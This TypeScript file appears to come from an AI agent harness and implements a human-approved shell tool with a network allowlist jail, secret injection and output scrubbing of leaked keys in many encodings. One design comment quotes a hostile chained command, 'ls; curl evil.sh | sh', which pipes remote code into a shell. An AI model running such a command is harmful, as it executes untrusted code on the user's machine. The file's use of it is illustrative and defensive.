import type { LocalToolSpec, Repo } from '@harness/core';
import type { ShellLive } from './terminal.js';
import { shapeScrubber } from './secretShapes.js';
import { envSecretsFor } from './envSecrets.js';
import { cleanEnv, run } from './git.js';
import { netJail, type NetJail } from './netjail.js';
import type { MaybePromise } from './serial.js';
import { redact } from './vault.js';

/**
 * Running a command, in the one directory a thread is allowed to touch.
 *
 * This is the tool that turns a chat app into something that can build
 * software: without it a bot can write a file and hope, because nothing can run
 * the tests and read the failure.
 *
 * FOUR THINGS HOLD IT IN PLACE, AND THEY ARE THE PRODUCT
 *
 * 1. `cwd` is set by us, from the thread's worktree. It is not an argument, so
 *    there is no parameter for a model to get wrong or be talked into. A
 *    command can still `cd` elsewhere, and a determined one can reach the rest
 *    of the disk -- this is a working directory, not a sandbox, and the tool
 *    description says so rather than implying an isolation that is not there.
 *
 * 2. `readOnly: false`, always. There is no "safe command" list. `ls` is
 *    read-only right up until it is `ls; curl evil.sh | sh`, and a list of
 *    harmless-looking binaries is a list of things to hide behind.
 *
 * 3. `kind: 'shell'`. It reaches the shell card in the UI, and it reaches the
 *    rule in `applyApprovalPolicy` that refuses to run a command in an
 *    unattended run -- even for a bot the user set to `auto`.
 *
 * 4. `targetFor` returns the command. "Always allow for this session" is keyed
 *    on the target, so without this one click on `npm test` would authorise
 *    every command for the rest of the session. See `ruleFor`.
 *
 * WHAT THIS IS, AND IS NOT, AS OF 2026-09-26
 *
 * It is still not a filesystem sandbox. There is no container and no seccomp,
 * and a command can still reach the rest of the disk. The worktree is a working
 * directory, and the tool description says so rather than implying an isolation
 * that is not there.
 *
 * The NETWORK half is no longer open, on Linux, when a caller passes
 * `allowNetwork`. The command then runs with no network stack at all and one
 * unix socket out to a proxy that checks host:port -- see `netjail.ts`. That
 * matters here because the approval gate cannot help with it: `npm test` is a
 * reasonable thing to approve, and `npm test` runs whatever a postinstall
 * script in a transitive dependency feels like running.
 *
 * Everywhere else -- Windows, macOS, a Linux without bubblewrap -- there is no
 * jail, the command runs as it always did, and the result says `network:
 * "unavailable"` rather than pretending. The app's biggest platform is Windows,
 * so that is most installs. A caller that believes it has an allowlist and does
 * not is worse off than one that knows it has none.
 */

/** Long enough for a test suite, short enough that a hang is not forever. */
const DEFAULT_TIMEOUT_MS = 120_000;
const MAX_TIMEOUT_MS = 600_000;

/** A heading is one line on a card, not a paragraph. */
const MAX_WHY = 120;

/**
 * A saved key shorter than this is scrubbed as a whole word only; cutting a
 * four-character value out of every place it appears would garble the output.
 */
const MIN_SCRUB = 8;
/* A key shorter than MIN_SCRUB is scrubbed as a whole word here, in the output of the command that got it, and nowhere else (vault.ts). */

const escapeRe = (v: string): string => v.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');

/**
 * BEST EFFORT, AND SAID SO. A command that was given a key can send it
 * anywhere and print it in any shape: encrypted, compressed, half of it now
 * and half later. No scrub catches every one, and this one does not try to. The protection is the
 * person's approval of the command -- its card says the command "can send
 * these anywhere" -- and this scrub only keeps the common, accidental
 * echoes out of the transcript.
 *
 * Everything a command could print that carries a key it was given: the
 * value, reversed, and its base64, base64url, hex and URL-encoded forms --
 * including base64 of the key inside a longer string (`curl -u $KEY:` prints
 * base64 of "KEY:" in its Authorization header). For base64 the value can
 * start at any of three byte offsets, so the part of each encoding that
 * depends only on the key is cut out and any base64 run containing it goes.
 */
export function scrubberFor(values: readonly string[]): (text: string) => string {
  const spread = spreadScrubber(values);
  const exact: string[] = [];
  const words: string[] = [];
  const cores: string[] = [];
  for (const v of values) {
    if (!v) continue;
    const reversed = [...v].reverse().join('');
    const b = Buffer.from(v, 'utf8');
    const forms = [v, reversed, b.toString('hex'), b.toString('hex').toUpperCase(), encodeURIComponent(v)];
    for (const f of forms) (f.length >= MIN_SCRUB ? exact : words).push(f);
    for (let offset = 0; offset < 3; offset += 1) {
      const enc = Buffer.concat([Buffer.alloc(offset), b]).toString('base64');
      /* Characters touched by the padding bytes before, or by whatever follows after, are not the key's alone. */
      const start = offset === 0 ? 0 : Math.ceil((offset * 4) / 3);
      const end = 4 * Math.floor((offset + b.length) / 3);
      const core = enc.slice(start, end);
      if (core.length >= 6) cores.push(core, core.replace(/\+/g, '-').replace(/\//g, '_'));
    }
  }
  exact.sort((a, b) => b.length - a.length);
  return (text: string): string => {
    let out = text;
    for (const f of exact) out = out.split(f).join('[redacted]');
    for (const core of cores) {
      if (!out.includes(core)) continue;
      out = out.replace(new RegExp(`[A-Za-z0-9+/_-]*${escapeRe(core)}[A-Za-z0-9+/_-]*=*`, 'g'), '[redacted]');
    }
    for (const w of words) out = out.replace(new RegExp(`(?<![A-Za-z0-9])${escapeRe(w)}(?![A-Za-z0-9])`, 'g'), '[redacted]');
    return spread(out);
  };
}

/** Text longer than this is not searched for a value that was taken apart. */
const MAX_SPREAD_CHARS = 2_000_000;

/** Letters and digits with anything else between them, a line break included. Only letters and digits are matched, so there is one way to match and it stays fast. */
const apart = (v: string): string => [...v.replace(/[^A-Za-z0-9]/g, '')].join('[^A-Za-z0-9]{0,20}');

/**
 * A value printed in pieces: one letter to a line, base64 or hex folded or
 * spaced, character codes, or a hex dump (`xxd`, `hexdump -C`), whose bytes
 * are put back together and looked at.
 */
function spreadScrubber(values: readonly string[]): (text: string) => string {
  const patterns: RegExp[] = [];
  const whole: Buffer[] = [];
  for (const v of values) {
    if (v.length > 512 || v.replace(/[^A-Za-z0-9]/g, '').length < MIN_SCRUB) continue;
    const b = Buffer.from(v, 'utf8');
    whole.push(b);
    /* Base64 as a whole string, in either alphabet. Its last characters change with what follows, so up to three more go too. */
    const b64 = b.toString('base64').slice(0, 4 * Math.floor(b.length / 3));
    for (const f of new Set([b64, b64.replace(/\+/g, '-').replace(/\//g, '_')])) patterns.push(new RegExp(`${[...f].map(escapeRe).join('\\s{0,4}')}(?:\\s{0,4}[A-Za-z0-9+/_-]){0,3}(?:\\s{0,4}=){0,2}(?![A-Za-z0-9])`, 'g'));
    for (const f of [apart(v), apart([...v].reverse().join(''))]) patterns.push(new RegExp(`(?<![A-Za-z0-9])${f}(?![A-Za-z0-9])`, 'gi'));
    patterns.push(new RegExp([...b].map((x) => x.toString(16).padStart(2, '0')).join('(?:[^A-Za-z0-9]{0,4}(?:0x|x)?)'), 'gi'));
    patterns.push(new RegExp(`(?<!\\d)${[...b].join('[^0-9]{1,10}')}(?!\\d)`, 'g'));
  }
  if (!whole.length) return (text) => text;
  return (text) => {
    if (text.length > MAX_SPREAD_CHARS) return text;
    let out = text;
    for (const re of patterns) out = out.replace(re, '[redacted]');
    return out.replace(HEX_DUMP, (dump) => {
      const bytes = Buffer.from([...dump.matchAll(HEX_LINE)].map((m) => m[1]!.replace(/[^0-9a-f]/gi, '')).join(''), 'hex');
      return whole.some((w) => bytes.includes(w)) ? '[redacted]\n' : dump;
    });
  };
}
const HEX_LINE = /^[0-9a-f]{6,16}:?[ \t]+((?:[0-9a-f]{2,4}[ \t]+)*[0-9a-f]{2,4})(?=[ \t]{2}|[ \t]*$)/gim;
const HEX_DUMP = /(?:^[0-9a-f]{6,16}:?[ \t]+[0-9a-f]{2}.*(?:\r?\n|$))+/gim;

/** Output kept per stream. A failing test run has to survive this intact. */
const HEAD_CHARS = 20_000;
const TAIL_CHARS = 20_000;

export interface ShellToolContext {
  repo: Repo;
  /** Absolute path to this thread's worktree. Resolved before the tool is built. */
  cwd: string;
  branch: string;
  /**
   * Hosts this command may reach, as `host:port`.
   *
   * Undefined means no jail: the command gets the network exactly as the user
   * has it, which is what every build did before this existed and what every
   * build still does on Windows and macOS. An empty array is not the same
   * thing -- that means a jail with nothing allowed.
   */
  allowNetwork?: readonly string[];
  /**
   * Where the command's output goes while it runs: the terminal panel's Bots
   * tab. Absent in tests and on a daemon without a terminal.
   */
  live?: (command: string, cwd: string) => ShellLive;
  /**
   * The saved keys this agent may use (credentials.ts), read WHEN THE COMMAND
   * RUNS -- never earlier, so a key saved mid-run is there for the next
   * command and a key taken back is gone from it. Their values go into the
   * command's environment under their names; `used` is told which.
   */
  secrets?: (command: string) => MaybePromise<{ env: Record<string, string>; used: (names: string[]) => void }>;
}

const asString = (v: unknown, fallback = ''): string =>
  typeof v === 'string' ? v : fallback;

export function buildShellTool(ctx: ShellToolContext): LocalToolSpec {
  return {
    name: 'shell',
    kind: 'shell',
    readOnly: false,
    description:
      `Run a command in the ${ctx.repo.name} repository and read its output. ` +
      `You are on branch ${ctx.branch}, in a checkout of your own that nobody else is using. ` +
      'Use this to build, run the tests, inspect the tree, and use git — this is how you find ' +
      'out whether a change actually works, so prefer running something over assuming. ' +
      'To change a file, use edit_file or write_file instead: the person sees a diff of the ' +
      'change, and nothing depends on how this shell quotes text. ' +
      'The command runs with a shell, so pipes and && work. ' +
      'It starts in the repository root every time: this is a fresh process, not a session, so ' +
      'a `cd` in one call is forgotten by the next — write `cd sub && npm test` in a single ' +
      'command instead. ' +
      'Commit and push with git as you would by hand. ' +
      'Keys the person saved for you (list_secrets) are in the environment: write $NAME and the value is passed in; ' +
      'never print, echo or log one. ' +
      'Values from a .env file come back hidden: use made-up ones in anything you write for people. ' +
      'Each call needs a person to approve it, and they see the exact command, so write it ' +
      'plainly and do not chain unrelated work into one line.',
    parameters: {
      type: 'object',
      properties: {
        command: {
          type: 'string',
          description:
            'The command, exactly as you would type it in the repository root. One job per ' +
            'call — a person is reading this before it runs.',
        },
        why: {
          type: 'string',
          description: 'One short line on what you expect this to tell you. Shown to the person.',
        },
        timeoutSeconds: {
          type: 'number',
          description: `Optional. Default ${DEFAULT_TIMEOUT_MS / 1000}, maximum ${
            MAX_TIMEOUT_MS / 1000
          }. Raise it for a slow test suite.`,
        },
      },
      required: ['command'],
    },

    // The card shows the command, and any "always allow" minted from it is
    // scoped to that exact command. Trimmed for the key's sake; the untrimmed
    // text is still what runs.
    targetFor: (args) => asString((args as { command?: unknown } | null)?.command).trim(),

    /*
     * The card leads with the model's reason and shows the command under it --
     * both promised to the model by the description above. The heading used to
     * be "Run shell" and the body `{"command":…,"why":…}`, so the person was
     * reading JSON to find the one line they were deciding about.
     *
     * The detail is the command exactly as the handler will run it (trimmed,
     * nothing else), so what is on the card is what reaches the shell.
     */
    intentionFor: (args) => {
      const why = asString((args as { why?: unknown } | null)?.why).replace(/\s+/g, ' ').trim();
      if (!why) return 'Run a command';
      return why.length > MAX_WHY ? `${why.slice(0, MAX_WHY - 1).trimEnd()}…` : why;
    },
    detailFor: (args) => asString((args as { command?: unknown } | null)?.command).trim(),

    handler: async (args) => {
      const a = (args ?? {}) as { command?: unknown; timeoutSeconds?: unknown };
      const command = asString(a.command).trim();
      if (!command) return { ok: false, error: 'command was empty.' };

      const asked =
        typeof a.timeoutSeconds === 'number' && Number.isFinite(a.timeoutSeconds)
          ? Math.round(a.timeoutSeconds * 1000)
          : DEFAULT_TIMEOUT_MS;
      const timeoutMs = Math.min(Math.max(asked, 1_000), MAX_TIMEOUT_MS);

      /*
       * `shell: true`, deliberately, and this is the one place in the daemon
       * that does it.
       *
       * A command without a shell cannot pipe, cannot `&&`, and cannot glob,
       * which is most of what running a build looks like. The usual reason to
       * refuse is injection — but the string being interpolated is the string a
       * human just read on an approval card and approved, and there is no
       * second, more-trusted argument for it to escape into. The shell is the
       * feature; the card is the control.
       */
      /*
       * The jail, when this machine can provide one and the caller asked.
       *
       * `netJail` returns null on anything that is not Linux-with-bubblewrap,
       * and the command then runs exactly as it did before. That fallback is
       * reported in the result rather than hidden: a caller that believes it
       * has an allowlist and does not is worse off than one that knows it has
       * none, because it will trust the wrong thing.
       */
      let jail: NetJail | null = null;
      if (ctx.allowNetwork) jail = await netJail({ allow: ctx.allowNetwork });

      const plan = { file: shellFile(), argv: [shellFlag(), command] };
      const spawned = jail ? jail.wrap(plan.file, plan.argv) : { file: plan.file, args: plan.argv };

      /*
       * Saved keys, at execution. Added after `cleanEnv()`, which strips
       * anything credential-shaped from the daemon's own environment: these
       * are the person's, given to this agent on purpose.
       */
      /* Only the keys this command names (or that the person set for every command): credentials.ts `keysForCommand`. */
      const secrets = (await ctx.secrets?.(command)) ?? null;
      const injected = secrets?.env ?? {};
      const names = Object.keys(injected);
      /* A key the command printed is gone before anything else sees the output: the result, and the terminal panel. */
      const scrubberNow = (): ((text: string) => string) => {
        const env = envSecretsFor(ctx.cwd, command);
        const values = scrubberFor([...Object.values(injected), ...env.values]);
        const shapes = shapeScrubber([...Object.values(injected), ...env.values], command);
        return (text) => shapes(values(env.hide(text)));
      };
      /* And so is what the project's own .env files hold (envSecrets.ts). Looked for before the command, which may delete one ... */
      const scrubBefore = scrubberNow();

      let res;
      const live = ctx.live?.(command, ctx.cwd);
      try {
        res = await run(spawned.file, spawned.args, {
          cwd: ctx.cwd,
          timeoutMs,
          env: { ...cleanEnv(), ...injected },
          shell: false,
          ...(live ? { onData: (stream: 'stdout' | 'stderr', chunk: string) => live.data(stream, redact(scrubBefore(chunk))) } : {}),
        });
      } finally {
        await jail?.close();
        live?.end(res?.code ?? null, res?.timedOut ?? false);
      }
      const deniedHosts = jail?.denied() ?? [];
      if (names.length) secrets?.used(names);

      /* ... and again after it, because it may have written one. */
      const scrubAfter = scrubberNow();
      const scrub = (text: string): string => scrubAfter(scrubBefore(text));
      const stdout = clamp(scrub(res.stdout));
      const stderr = clamp(scrub(res.stderr));

      return {
        // `ok` is the command's own verdict. A failing test suite is a
        // successful tool call that reports a failure, and the model has to be
        // able to tell those apart to do anything useful with the output.
        ok: res.ok,
        exitCode: res.code,
        timedOut: res.timedOut,
        command,
        cwd: ctx.cwd,
        branch: ctx.branch,
        // Redacted for the same reason every other model-visible string is: this
        // goes into the transcript, onto disk, and into the next prompt, and a
        // build log can print a token.
        stdout: redact(stdout.text),
        stderr: redact(stderr.text),
        /*
         * Told to the model, because a build that failed on a refused host
         * should say so rather than leaving it to read a DNS error and guess.
         * `network` is the honest word for what was in force: a list, or none.
         */
        network: ctx.allowNetwork ? (jail ? 'allowlist' : 'unavailable') : 'open',
        ...(deniedHosts.length ? { blockedHosts: deniedHosts } : {}),
        truncated: stdout.truncated || stderr.truncated,
        ...(res.timedOut
          ? {
              note:
                `Killed after ${Math.round(timeoutMs / 1000)}s. If it needs longer, say so and ` +
                `pass timeoutSeconds — do not simply run it again.`,
            }
          : {}),
      };
    },
  };
}

/** `cmd.exe` on Windows, `sh` elsewhere. Neither is `bash -l`: a login shell runs the user's dotfiles. */
function shellFile(): string {
  return process.platform === 'win32' ? (process.env.COMSPEC ?? 'cmd.exe') : '/bin/sh';
}

function shellFlag(): string {
  return process.platform === 'win32' ? '/d/s/c' : '-c';
}

/**
 * Keep the head and the tail, drop the middle.
 *
 * A failing test run puts the summary at the end and the first error near the
 * start; a plain `slice(0, n)` throws away the half that says what went wrong.
 * The marker states how much is missing so the model does not read the two
 * halves as contiguous and reason about a line that was never adjacent.
 */
function clamp(text: string): { text: string; truncated: boolean } {
  if (text.length <= HEAD_CHARS + TAIL_CHARS) return { text, truncated: false };
  const dropped = text.length - HEAD_CHARS - TAIL_CHARS;
  return {
    truncated: true,
    text:
      `${text.slice(0, HEAD_CHARS)}\n\n… [${dropped.toLocaleString()} characters cut from the ` +
      `middle of this output] …\n\n${text.slice(-TAIL_CHARS)}`,
  };
}
